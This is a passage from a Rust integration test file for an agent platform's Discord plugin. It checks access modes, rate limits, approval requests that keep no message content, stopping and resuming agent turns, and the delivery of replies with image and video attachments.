        .await
        .unwrap();
    assert!(
        !s.store
            .plugin_instance(&original.id)
            .await
            .unwrap()
            .unwrap()
            .unlimited_messages
    );
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn public_support_channels_accept_any_agent_and_stay_quiet_when_nothing_is_needed() {
    let (_root, s, connection) = fixture().await;
    s.plugins.fix_rate_limit_time(now());
    let (mock, server) = mock(&s).await;
    let support = s
        .agent_fixture(
            json!({
                "name": "Support",
                "access": { "projects": [], "skills": [], "mcps": [], "installation": false, "sandbox": "read-only" },
            }),
            None,
        )
        .await
        .unwrap();
    let input = |agent: &Value, settings: Value| {
        json!({
            "name": "#support",
            "settings": settings,
            "accessMode": "everyone",
            "userIds": [],
            "agentId": agent["id"],
            "projectId": null,
            "maxMessagesPerHour": 20,
            "maxPerPersonPerHour": 2,
            "enabled": true,
        })
    };
    let channel = json!({ "guildId": "100", "channelId": "200", "messageContent": true, "everyMessage": true });
    // The owner chooses the agent, even one that can run commands for anyone in a channel.
    let broad = s.agent_snapshot(&connection.agent_id).await.unwrap();
    common::save_plugin(
        &s,
        "discord",
        &input(&broad, channel.clone()),
        Some(&connection.id),
    )
    .await
    .unwrap();
    // Answering every message needs Message Content: the package turns it on.
    let missing = json!({ "guildId": "100", "channelId": "200", "everyMessage": true });
    let saved = common::save_plugin(
        &s,
        "discord",
        &input(&support, missing),
        Some(&connection.id),
    )
    .await
    .unwrap();
    assert_eq!(saved["settings"]["messageContent"], true);
    let saved = common::save_plugin(
        &s,
        "discord",
        &input(&support, channel),
        Some(&connection.id),
    )
    .await
    .unwrap();
    let connection: Connection = serde_json::from_value(saved).unwrap();
    let mut session = session(&s, "discord").await;

    // A stranger's unmentioned message is a request, handled without any visible trace.
    let chatter = |id: &str, author: &str, content: &str| {
        let mut value = message(id, author, content);
        value["mentions"] = json!([]);
        value
    };
    assert!(
        accept(
            &s,
            &connection,
            chatter("600", "301", "thanks, that worked")
        )
        .await
        .unwrap()
    );
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    assert_eq!(delivery["reply"]["deferred"], true);
    let activity = common::plugin_activity(&s.store).await.unwrap();
    assert!(text(&activity[0], "preview").starts_with("(Message from Sarah"));
    finish_turn(&s, &delivery, "NO_REPLY").await;
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert!(
        common::plugin_deliveries(&s.store)
            .await
            .unwrap()
            .is_empty()
    );
    assert!(
        mock.requests
            .lock()
            .await
            .iter()
            .all(|call| call.method == "DELETE"),
        "no post, reaction, typing or thread"
    );

    // A real question gets its thread once the agent has an answer.
    assert!(
        accept(
            &s,
            &connection,
            chatter("601", "301", "How do I reset my password?")
        )
        .await
        .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    finish_turn(&s, &delivery, "Use the reset link on the sign-in page.").await;
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(
        mock.posts("/api/v10/channels/200/messages/601/threads")
            .await[0]["name"],
        "How do I reset my password?"
    );
    assert_eq!(
        mock.posts("/api/v10/channels/601/messages").await[0]["content"],
        "Use the reset link on the sign-in page."
    );
    assert_eq!(
        mock.called(
            "PUT",
            "/api/v10/channels/200/messages/601/reactions/%E2%9C%85/@me"
        )
        .await,
        1
    );

    // Each person has an hourly limit; the third message stays silent and starts nothing.
    assert!(
        accept(&s, &connection, chatter("602", "301", "one more thing"))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert!(
        common::plugin_deliveries(&s.store)
            .await
            .unwrap()
            .is_empty()
    );
    assert!(
        mock.posts("/api/v10/channels/200/messages")
            .await
            .is_empty()
    );

    // Only whoever started a conversation can stop it.
    let threads = ["601"];
    let stop = |id: &str, author: &str| {
        let mut value = message(id, author, "<@400> stop");
        value["channel_id"] = json!("601");
        value
    };
    let binding = s.store.instances_fixture().await.unwrap();
    assert_eq!(binding[0]["accessMode"], "everyone");
    for (id, author) in [("603", "302"), ("604", "301")] {
        accept_in(&s, &connection, &threads, stop(id, author))
            .await
            .unwrap();
        runtime::pump(&s, &connection, &mut session).await.unwrap();
    }
    assert_eq!(
        mock.called(
            "PUT",
            "/api/v10/channels/601/messages/603/reactions/%E2%9D%8C/@me"
        )
        .await,
        1
    );
    assert_eq!(
        mock.called(
            "PUT",
            "/api/v10/channels/601/messages/604/reactions/%E2%8F%B9%EF%B8%8F/@me"
        )
        .await,
        1
    );

    // Granting the agent a plugin such as 1Password later keeps the public connection.
    common::save_plugin(
        &s,
        "onepassword",
        &json!({
            "name": "Prod", "enabled": true,
            "secrets": { "token": "ops_fixture" }, "agentIds": [support["id"]],
        }),
        None,
    )
    .await
    .unwrap();
    assert!(
        accept(&s, &connection, chatter("605", "303", "hello?"))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let deliveries = common::plugin_deliveries(&s.store).await.unwrap();
    assert_eq!(deliveries.len(), 1);
    assert_eq!(deliveries[0]["reply"]["message"], "605");
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn access_requests_wait_for_approval_without_storing_content() {
    let (_root, s, connection) = fixture().await;
    s.plugins.fix_rate_limit_time(now());
    let (mock, server) = mock(&s).await;
    let saved = common::save_plugin(
        &s,
        "discord",
        &json!({
            "name": "#support on Acme",
            "settings": { "guildId": "100", "channelId": "200" },
            "accessMode": "requests",
            "userIds": [],
            "agentId": connection.agent_id,
            "projectId": null,
            "enabled": true,
        }),
        Some(&connection.id),
    )
    .await
    .unwrap();
    let connection: Connection = serde_json::from_value(saved).unwrap();
    let mut session = session(&s, "discord").await;
    for id in ["600", "601"] {
        assert!(
            !accept(
                &s,
                &connection,
                message(id, "301", "<@400> private question")
            )
            .await
            .unwrap()
        );
    }
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert!(
        !accept(
            &s,
            &connection,
            message("602", "301", "<@400> private question")
        )
        .await
        .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let requests = common::plugin_requests(&s.store).await.unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0]["name"], "Sarah");
    assert_eq!(requests[0]["mentions"], 3);
    // The script answered once, and nothing the person wrote was kept anywhere.
    assert_eq!(mock.requests.lock().await.len(), 1);
    assert!(text(&mock.requests.lock().await[0].body, "content").contains("approve"));
    let stored = serde_json::to_string(&json!({
        "requests": common::plugin_requests(&s.store).await.unwrap(),
        "events": common::plugin_events(&s.store).await.unwrap(),
        "activity": common::plugin_activity(&s.store).await.unwrap(),
    }))
    .unwrap();
    assert!(!stored.contains("private question"));

    // Approval applies to the running worker without a new revision.
    common::plugin_people(&s, "discord", &connection.id, "301", "approve")
        .await
        .unwrap();
    assert!(
        accept(&s, &connection, message("603", "301", "<@400> now allowed"))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(common::plugin_deliveries(&s.store).await.unwrap().len(), 1);

    assert!(
        !accept(&s, &connection, message("610", "302", "<@400> hi"))
            .await
            .unwrap()
    );
    common::plugin_people(&s, "discord", &connection.id, "302", "deny")
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let notices = mock.requests.lock().await.len();
    assert!(
        !accept(&s, &connection, message("611", "302", "<@400> hi"))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(
        mock.requests.lock().await.len(),
        notices,
        "denied people stay silent"
    );

    let overview = serde_json::to_value(connections::overview(&s).await.unwrap()).unwrap();
    assert_eq!(overview[0]["userIds"], json!(["301"]));
    assert_eq!(
        overview[0]["people"],
        json!([{ "id": "301", "name": "Sarah" }])
    );
    assert_eq!(overview[0]["requests"], json!([]));
    assert_eq!(overview[0]["usage"]["hour"], 1);
    assert_eq!(overview[0]["activity"][0]["name"], "Sarah");

    common::plugin_people(&s, "discord", &connection.id, "301", "remove")
        .await
        .unwrap();
    common::enable_plugin(&s, "discord", &connection.id, &json!({ "enabled": false }))
        .await
        .unwrap();
    assert_eq!(
        accept(&s, &connection, message("605", "301", "<@400> hi"))
            .await
            .unwrap_err()
            .status,
        403
    );
    connections::remove(&s, "discord", &connection.id)
        .await
        .unwrap();
    s.store
        .read(|db| {
            for table in [
                "plugin_events",
                "plugin_deliveries",
                "plugin_requests",
                "plugin_activity",
                "plugin_storage",
                "plugin_http_receipts",
                "plugin_timers",
            ] {
                let count: i64 =
                    db.0.query_row(&format!("SELECT count(*) FROM {table}"), [], |row| {
                        row.get(0)
                    })?;
                assert_eq!(count, 0, "{table}");
            }
            Ok(())
        })
        .await
        .unwrap();
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn rate_limits_and_changed_agent_access_stop_admission() {
    let (root, s, connection) = fixture().await;
    s.plugins.fix_rate_limit_time(now());
    for id in ["500", "501"] {
        work::submit(
            &s,
            &context(&connection, &plugin_message(&connection, id)),
            &json!({ "text": "hello" }),
        )
        .await
        .unwrap();
    }
    assert_eq!(
        work::submit(
            &s,
            &context(&connection, &plugin_message(&connection, "502")),
            &json!({ "text": "too many" })
        )
        .await
        .unwrap_err()
        .status,
        429
    );
    // Scripts can't act for someone else or outside a message.
    let mut stranger = plugin_message(&connection, "503");
    stranger["authorId"] = json!("999");
    assert_eq!(
        work::submit(
            &s,
            &context(&connection, &stranger),
            &json!({ "text": "x" })
        )
        .await
        .unwrap_err()
        .status,
        403
    );
    let mut timer = plugin_message(&connection, "504");
    timer["name"] = json!("timer");
    assert_eq!(
        work::submit(&s, &context(&connection, &timer), &json!({ "text": "x" }))
            .await
            .unwrap_err()
            .status,
        403
    );

    let mut agent = s.agent_snapshot(&connection.agent_id).await.unwrap();
    agent["access"]["projects"] = Value::Null;
    s.agent_fixture(agent, Some(&connection.agent_id))
        .await
        .unwrap();
    assert_eq!(
        accept(&s, &connection, message("505", "300", "<@400> hi"))
            .await
            .unwrap_err()
            .status,
        403
    );
    // Listed people may reach the main agent, with every project and installation access.
    common::save_plugin(
        &s,
        "discord",
        &json!({
            "name": "Broad",
            "settings": { "guildId": "100", "channelId": "200" },
            "userIds": ["300"],
            "agentId": MAIN_AGENT_ID,
            "enabled": true,
            "token": "synthetic_discord_token",
        }),
        None,
    )
    .await
    .unwrap();
    // The agent still has to reach the delegation's project.
    let project = s
        .project_fixture(json!({ "name": "Elsewhere", "path": root.path() }), None)
        .await
        .unwrap();
    let elsewhere = s
        .agent_fixture(
            json!({ "name": "Elsewhere", "access": { "projects": [], "installation": false } }),
            None,
        )
        .await
        .unwrap();
    let unreachable = common::save_plugin(
        &s,
        "discord",
        &json!({
            "name": "Elsewhere",
            "settings": { "guildId": "100", "channelId": "200" },
            "userIds": ["300"],
            "agentId": elsewhere["id"],
            "projectId": project["id"],
            "enabled": true,
            "token": "synthetic_discord_token",
        }),
        None,
    )
    .await
    .unwrap_err();
    assert_eq!(
        unreachable.message,
        "This agent can’t open the selected project."
    );
    for settings in [
        json!({ "guildId": "100" }),
        json!({ "guildId": "100", "channelId": "x" }),
        json!({ "guildId": "100", "channelId": "200", "extra": 1 }),
    ] {
        let result = common::save_plugin(
            &s,
            "discord",
            &json!({
                "name": "Bad",
                "settings": settings,
                "userIds": ["300"],
                "agentId": connection.agent_id,
                "enabled": false,
                "token": "t",
            }),
            None,
        )
        .await;
        assert!(result.is_err());
    }
}

fn plugin_message(connection: &Connection, external_id: &str) -> Value {
    json!({
        "name": "message",
        "revision": connection.revision,
        "authorId": "300",
        "payload": { "id": external_id, "author": { "id": "300", "name": "Sarah" } },
    })
}

async fn owner_post(s: &Arc<Service>, path: &str, body: Value) {
    let app = cairn_installation::http::router(s.clone()).await.unwrap();
    let request = common::request("POST", path)
        .extension(cairn_installation::auth::InstallationIdentity::trusted(
            cairn_installation::auth::InstallationRole::Owner,
            "fixture-owner",
        ))
        .header("content-type", "application/json")
        .body(Body::from(body.to_string()))
        .unwrap();
    let response = common::send(&app, request).await;
    assert_eq!(
        response.status(),
        StatusCode::OK,
        "{}",
        common::read_json(response).await
    );
}

async fn stop_plugin_turn_for_wait(
    s: &Arc<Service>,
    connection: &Connection,
) -> (String, String, String) {
    let event = plugin_message(connection, "500");
    let receipt = work::submit(
        s,
        &context(connection, &event),
        &json!({ "text": "Check the job" }),
    )
    .await
    .unwrap();
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    let chat_id = text(&receipt, "chatId");
    let run_id = text(&s.conversation_boundary(chat_id).await.unwrap(), "id").to_owned();
    let turn = text(&receipt, "messageId");
    s.chat_acknowledge(&run_id, turn).await.unwrap();
    s.store
        .change_run(
            &run_id,
            cairn_installation::runs::RunChanges::status(cairn_contracts::RunStatus::Running),
        )
        .await
        .unwrap();
    let idle = now() - 11 * 60_000;
    // The earlier attempt failed before an account switch, without an
    // explicit retry event. It does not answer the original delivery.
    s.store
        .event(&run_id, &EventKind::TurnFailed, "Previous account", None)
        .await
        .unwrap();
    s.store
        .event(&run_id, &EventKind::TurnStarted, "", None)
        .await
        .unwrap();
    let silent_run = run_id.clone();
    s.store
        .transaction(move |db| {
            db.0.execute(
                "UPDATE events SET created_at=? WHERE chat_id=?",
                rusqlite::params![idle, silent_run],
            )?;
            Ok(())
        })
        .await
        .unwrap();
    let wakeup = cairn_installation::config::id();
    let mut chat = s.conversation_boundary(chat_id).await.unwrap();
    chat["wakeup"] = json!({
        "id": wakeup, "messageId": turn, "reason": "Wait for the job", "seconds": 60,
        "createdAt": idle, "wakeAt": idle + 60_000,
    });
    s.store.save_conversation_boundary(chat).await.unwrap();

    owner_post(
        s,
        &format!("/api/chats/{chat_id}/wait/resume"),
        json!({ "wakeupId": wakeup }),
    )
    .await;
    (chat_id.to_owned(), run_id, wakeup)
}

#[tokio::test]
async fn discord_follows_scheduled_checks_and_delivers_the_final_images_and_video() {
    let (root, s, connection) = fixture().await;
    let (mock, server) = mock(&s).await;
    let mut session = session(&s, "discord").await;
    accept(
        &s,
        &connection,
        message("500", "300", "<@400> Show the result"),
    )
    .await
    .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    let chat = text(&delivery, "chatId");
    let mut turn = text(&delivery, "id").to_owned();
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    s.chat_acknowledge(chat, &turn).await.unwrap();

    let files = root.path().join("data/artifacts");
    std::fs::create_dir_all(&files).unwrap();
    let mut links = String::new();
    for (name, media, bytes) in [
        ("battle.png", "image/png", PNG),
        ("turn.mp4", "video/mp4", b"synthetic clip".as_slice()),
    ] {
        let id = cairn_installation::config::id();
        std::fs::write(files.join(&id), bytes).unwrap();
        s.store
            .event(
                chat,
                &EventKind::Artifact,
                name,
                Some(json!({
                    "id": id, "name": name, "mediaType": media, "size": bytes.len()
                })),
            )
            .await
            .unwrap();
        links.push_str(&format!("\n![{name}](artifact:{id})"));

        let wakeup = cairn_installation::config::id();
        let mut boundary = s.conversation_boundary(chat).await.unwrap();
        boundary["wakeup"] = json!({
            "id": wakeup, "messageId": turn, "reason": "Private job name",
            "seconds": 60, "createdAt": now() - 61_000, "wakeAt": now() - 1000,
        });
        s.store.save_conversation_boundary(boundary).await.unwrap();
        complete_turn(&s, chat, "I will check").await;
        common::set_checkpoint(
            &s.store,
            chat,
            json!({
                "completed": true, "launched": true, "launchedTurn": turn,
            }),
        )
        .await;
        s.store
            .change_run(
                chat,
                cairn_installation::runs::RunChanges {
                    status: Some(cairn_contracts::RunStatus::Succeeded),
                    recovery_pending: Some(false),
                    session_id: Some(Some("saved-session".into())),
                    workspace: Some(Some("/saved/workspace".into())),
                    ..Default::default()
                },
            )
            .await
            .unwrap();
        due(&s).await;
        runtime::pump(&s, &connection, &mut session).await.unwrap();
        assert_eq!(common::plugin_deliveries(&s.store).await.unwrap().len(), 1);
        let posts = mock.posts("/api/v10/channels/500/messages").await;
        assert_eq!(posts.len(), 1);
        assert_eq!(posts[0]["content"], "⏳ Waiting for a scheduled check");

        s.chat_tick(&std::collections::HashSet::new())
            .await
            .unwrap();
        let resumed = s.store.run(chat).await.unwrap();
        assert_eq!(
            resumed["chatExecution"]["messageId"],
            wakeup,
            "after {name}: status {}, error {}",
            resumed["status"],
            s.chat_detail(chat).await.unwrap()["error"]
        );
        turn = wakeup;
        due(&s).await;
        runtime::pump(&s, &connection, &mut session).await.unwrap();
        assert!(mock.requests.lock().await.iter().any(|call| {
            call.method == "PATCH" && call.body["content"] == "⏳ Resumed · Thinking"
        }));
        assert!(
            common::plugin_reply(&s, &connection, &delivery)
                .await
                .unwrap()
                .is_none()
        );
    }

    complete_turn(&s, chat, &format!("Verified{links}")).await;
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let posts = mock.posts("/api/v10/channels/500/messages").await;
    assert_eq!(posts.len(), 2);
    let upload = posts[1].as_str().unwrap();
    for expected in [
        r#""content":"Verified""#,
        r#""description":"battle.png""#,
        "image/png",
        r#""description":"turn.mp4""#,
        "video/mp4",
        "synthetic clip",
    ] {
        assert!(upload.contains(expected), "{upload}");
    }
    assert!(!upload.contains("artifact:") && !upload.contains("I will check"));
    assert!(
        common::plugin_deliveries(&s.store)
            .await
            .unwrap()
            .is_empty()
    );
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn discord_keeps_the_answer_when_upload_permission_is_missing() {
    let (root, s, connection) = fixture().await;
    let (mock, server) = mock(&s).await;
    let mut session = session(&s, "discord").await;
    accept(&s, &connection, message("520", "300", "<@400> Screenshot"))
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    start_delivery_turn(&s, &delivery).await;
    let chat = text(&delivery, "chatId");
    let files = root.path().join("data/artifacts");
    std::fs::create_dir_all(&files).unwrap();
    let id = cairn_installation::config::id();
    std::fs::write(files.join(&id), PNG).unwrap();
    s.store
        .event(
            chat,
            &EventKind::Artifact,
            "Screenshot",
            Some(json!({
                "id": id, "name": "shot.png", "mediaType": "image/png", "size": PNG.len()
            })),
        )
        .await
        .unwrap();
    complete_turn(&s, chat, &format!("Fixed. ![Result](artifact:{id})")).await;
    mock.statuses.lock().await.push(403);
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let posts = mock.posts("/api/v10/channels/520/messages").await;
    assert_eq!(posts.len(), 2);
    assert!(posts[0].as_str().unwrap().contains("shot.png"));
    assert_eq!(
        posts[1]["content"],
        "Fixed.\n\nDiscord could not attach the files. They are available in Cairn."
    );
    assert!(posts[1].get("attachments").is_none());
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn a_plugin_delivery_waits_for_the_explicitly_resumed_wakeup() {
    let (_root, s, connection) = fixture().await;
    let (_, run_id, wakeup) = stop_plugin_turn_for_wait(&s, &connection).await;
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    // The provider flushed its reply after the durable stop was accepted.
    complete_turn(&s, &run_id, "The stopped turn's reply").await;
    assert!(
        common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .is_none()
    );
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    let continued = s.store.run(&run_id).await.unwrap();
    assert_eq!(continued["chatExecution"]["messageId"], wakeup);
    assert!(
        common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .is_none()
    );

    let question = "d".repeat(64);
    s.question_receive(
        &run_id,
        json!({
            "id": question,
            "blocking": true,
            "fields": [{
                "id": "result", "title": "Use the result?", "secret": false,
                "options": [
                    { "id": "yes", "label": "Yes", "description": "" },
                    { "id": "no", "label": "No", "description": "" },
                ],
            }],
        }),
    )
    .await
    .unwrap();
    let pending = common::plugin_questions(&s, &connection, &delivery)
        .await
        .unwrap();
    assert_eq!(pending.len(), 1);
    assert_eq!(pending[0]["id"], question);
    s.question_complete(&run_id).await.unwrap();

    complete_turn(&s, &run_id, "The job passed").await;
    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        (reply.text.as_str(), reply.status),
        ("The job passed", "completed")
    );
}

#[tokio::test]
async fn plugin_stop_discards_an_accepted_wait_after_the_previous_turn_stops() {
    let (_root, s, connection) = fixture().await;
    let (chat, run, wakeup) = stop_plugin_turn_for_wait(&s, &connection).await;
    s.chat_pause(&chat, true).await.unwrap();
    let stopping = s.chat_detail(&chat).await.unwrap();
    assert_eq!(stopping["execution"]["status"], "cancelled");
    assert_eq!(stopping["waitResume"]["state"], "stopping");
    assert_eq!(stopping["wakeup"]["id"], wakeup);

    let event = plugin_message(&connection, "501");
    let stopped = work::cancel(
        &s,
        &context(&connection, &event),
        &json!({ "conversation": chat }),
    )
    .await
    .unwrap();
    assert_eq!(stopped["stopped"], true);
    let detail = s.chat_detail(&chat).await.unwrap();
    assert_eq!(detail["paused"], true);
    assert!(detail["wakeup"].is_null(), "{detail}");

    s.chat_pause(&chat, false).await.unwrap();
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    let run = s.store.run(&run).await.unwrap();
    assert_ne!(run["chatExecution"]["messageId"], wakeup);
}

#[tokio::test]
async fn cancelling_a_queued_wait_resume_keeps_later_replies_out_of_the_plugin_delivery() {
    let (_root, s, connection) = fixture().await;
    let (chat_id, run_id, wakeup) = stop_plugin_turn_for_wait(&s, &connection).await;
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    assert_eq!(
        s.store.run(&run_id).await.unwrap()["chatExecution"]["messageId"],
        wakeup
    );

    owner_post(&s, &format!("/api/chats/{chat_id}/stop"), json!({})).await;
    s.worker.tick(&s).await.unwrap();
    assert_eq!(s.store.run(&run_id).await.unwrap()["status"], "cancelled");

    let later = cairn_installation::config::id();
    s.chat_send(
        &chat_id,
        json!({ "id": later, "text": "A separate request", "mode": "queue" }),
    )
    .await
    .unwrap();
    s.chat_pause(&chat_id, false).await.unwrap();
    // The tick first settles any unsent input and then dispatches the next turn.
    for _ in 0..2 {
        s.chat_tick(&std::collections::HashSet::new())
            .await
            .unwrap();
    }
    assert_eq!(
        s.store.run(&run_id).await.unwrap()["chatExecution"]["messageId"],
        later
    );
    s.chat_acknowledge(&run_id, &later).await.unwrap();
    s.store
        .event(
            &run_id,
            &EventKind::ItemCompleted,
            "Private later reply",
            Some(json!({ "item": { "type": "agent_message", "text": "Private later reply" } })),
        )
        .await
        .unwrap();
    s.store
        .event(
            &run_id,
            &EventKind::Artifact,
            "Private later file",
            Some(json!({ "id": "later-file", "name": "private.txt" })),
        )
        .await
        .unwrap();
    s.store
        .event(&run_id, &EventKind::TurnCompleted, "", None)
        .await
        .unwrap();

    let assert_cancelled_reply = async || {
        let reply = common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .unwrap();
        assert_eq!(reply.status, "cancelled");
        assert!(!reply.text.contains("Private later reply"), "{reply:?}");
        assert!(reply.files.is_empty(), "{reply:?}");
    };
    assert_cancelled_reply().await;

    // The following turn still bounds the reply search if the stop event is absent.
    let stopped_run = run_id.clone();
    let stopped_wakeup = wakeup.clone();
    s.store.transaction(move |db| {
        let changed = db.0.execute(
            "UPDATE events SET text='Unrecorded stop' WHERE chat_id=? AND type='status' AND text='cancelled'
             AND id IN (SELECT event_id FROM stopped_turn_events WHERE turn_id=?)",
            rusqlite::params![stopped_run, stopped_wakeup],
        )?;
        assert_eq!(changed, 1);
        Ok(())
    }).await.unwrap();
    assert_cancelled_reply().await;
}

async fn submit_logs_followup(
    s: &Service,
    connection: &Connection,
    chat_id: &str,
) -> (String, Value) {
    let event = plugin_message(connection, "501");
    let receipt = work::submit(
        s,
        &context(connection, &event),
        &json!({ "text": "Also check the logs" }),
    )
    .await
    .unwrap();
    assert_eq!(receipt["chatId"], chat_id);
    let message = text(&receipt, "messageId");
    let delivery = common::plugin_deliveries(&s.store)
        .await
        .unwrap()
        .into_iter()
        .find(|delivery| delivery["id"] == message)
        .unwrap();
    (message.to_owned(), delivery)
}

#[tokio::test]
async fn a_queued_plugin_delivery_survives_replacing_the_stopped_turns_wait() {
    let (_root, s, connection) = fixture().await;
    let (chat_id, run_id, _) = stop_plugin_turn_for_wait(&s, &connection).await;
    let (message, delivery) = submit_logs_followup(&s, &connection, &chat_id).await;
    let detail = s.chat_detail(&chat_id).await.unwrap();
    assert!(detail["wakeup"].is_null());
    assert_eq!(detail["execution"]["status"], "cancelled");
    let stopped_message = text(&detail["execution"]["chatExecution"], "messageId");
    let stopped_delivery = common::plugin_deliveries(&s.store)
        .await
        .unwrap()
        .into_iter()
        .find(|delivery| delivery["id"] == stopped_message)
        .unwrap();
    s.store
        .event(&run_id, &EventKind::TurnCompleted, "", None)
        .await
        .unwrap();
    let stopped_reply = common::plugin_reply(&s, &connection, &stopped_delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(stopped_reply.status, "cancelled");
    assert!(
        common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .is_none()
    );

    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    let next = s.store.run(&run_id).await.unwrap();
    assert_eq!(next["chatExecution"]["messageId"], message);
    s.chat_acknowledge(&run_id, &message).await.unwrap();
    complete_turn(&s, &run_id, "The logs are clean").await;
    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        (reply.text.as_str(), reply.status),
        ("The logs are clean", "completed")
    );
}

#[tokio::test]
async fn stopping_a_dispatched_wait_keeps_a_queued_plugins_reply_open() {
    let (_root, s, connection) = fixture().await;
    let (chat, run, wakeup) = stop_plugin_turn_for_wait(&s, &connection).await;
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    assert_eq!(
        s.store.run(&run).await.unwrap()["chatExecution"]["messageId"],
        wakeup
    );
    s.store
        .save_checkpoint_boundary(
            &run,
            json!({ "launched": true, "launchedTurn": wakeup, "completed": false }),
        )
        .await
        .unwrap();
    s.store
        .change_run(
            &run,
            cairn_installation::runs::RunChanges {
                status: Some(cairn_contracts::RunStatus::Running),
                recovery_pending: Some(false),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    let (message, delivery) = submit_logs_followup(&s, &connection, &chat).await;

    owner_post(&s, &format!("/api/chats/{chat}/stop"), json!({})).await;
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    assert_eq!(s.store.run(&run).await.unwrap()["status"], "cancelled");
    assert!(
        s.chat_detail(&chat).await.unwrap()["messages"]
            .as_array()
            .unwrap()
            .iter()
            .any(|entry| { entry["id"] == message && entry["status"] == "queued" })
    );
    let pending = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap();
    assert!(pending.is_none(), "{pending:?}");

    s.chat_pause(&chat, false).await.unwrap();
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    assert_eq!(
        s.store.run(&run).await.unwrap()["chatExecution"]["messageId"],
        message
    );
    s.chat_acknowledge(&run, &message).await.unwrap();
    complete_turn(&s, &run, "The logs are clean").await;
    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        (reply.text.as_str(), reply.status),
        ("The logs are clean", "completed")
    );
}

struct ReplyTurn<'a> {
    service: &'a Service,
    receipt: Value,
    run_id: String,
}

impl<'a> ReplyTurn<'a> {
    async fn start(service: &'a Arc<Service>, connection: &Connection) -> Self {
        let event = plugin_message(connection, "500");
        let receipt = work::submit(
            service,
            &context(connection, &event),
            &json!({ "text": "hello" }),
        )
        .await
        .unwrap();
        service
            .chat_tick(&std::collections::HashSet::new())
            .await
            .unwrap();
        let chat = service
            .conversation_boundary(text(&receipt, "chatId"))
            .await
            .unwrap();
        Self {
            service,
            receipt,
            run_id: text(&chat, "id").to_owned(),
        }
    }

    async fn event(&self, kind: &str, text: &str, payload: Option<Value>) {
        self.service
            .store
            .event(&self.run_id, &EventKind::from_adapter(kind), text, payload)
            .await
            .unwrap();
    }

    async fn user_message(&self) {
        self.event(
            "chat.user",
            "hello",
            Some(json!({ "messageId": self.receipt["messageId"] })),
        )
        .await;
    }

    async fn answer_next_message(&self) {
        self.event(
            "chat.user",
            "something else",
            Some(json!({ "messageId": "next" })),
        )
        .await;
        self.event("turn.started", "", None).await;
        let answer = json!({ "item": { "type": "agent_message", "text": "the other answer" } });
        self.event("item.completed", "the other answer", Some(answer))
            .await;
        self.event("turn.completed", "", None).await;
        self.service
            .store
            .change_run(
                &self.run_id,
                cairn_installation::runs::RunChanges {
                    status: Some(cairn_contracts::RunStatus::Succeeded),
                    boundary: Some(serde_json::json!({"chatExecution": { "messageId": "next" }})),
                    ..Default::default()
                },
            )
            .await
            .unwrap();
    }

    async fn retry_after_overload(&self) {
        // Claude Code says an API error as a reply before the turn fails.
        let echo = json!({ "item": { "type": "agent_message", "text": OVERLOADED } });
        self.event("item.completed", OVERLOADED, Some(echo)).await;
        self.event(
            "turn.failed",
            OVERLOADED,
            Some(json!({ "error": { "message": OVERLOADED } })),
        )
        .await;
        let retry = json!({ "retry": { "attempt": 1, "limit": 3 } });
        self.event("retry.scheduled", "Temporary agent error.", Some(retry))
            .await;
        self.event("turn.started", "", None).await;
    }
}

const OVERLOADED: &str = "API Error: 529 Overloaded";

#[tokio::test]
async fn plugin_delivery_does_not_follow_an_unrelated_scheduled_check() {
    let (_root, s, connection) = fixture().await;
    let turn = ReplyTurn::start(&s, &connection).await;
    turn.user_message().await;
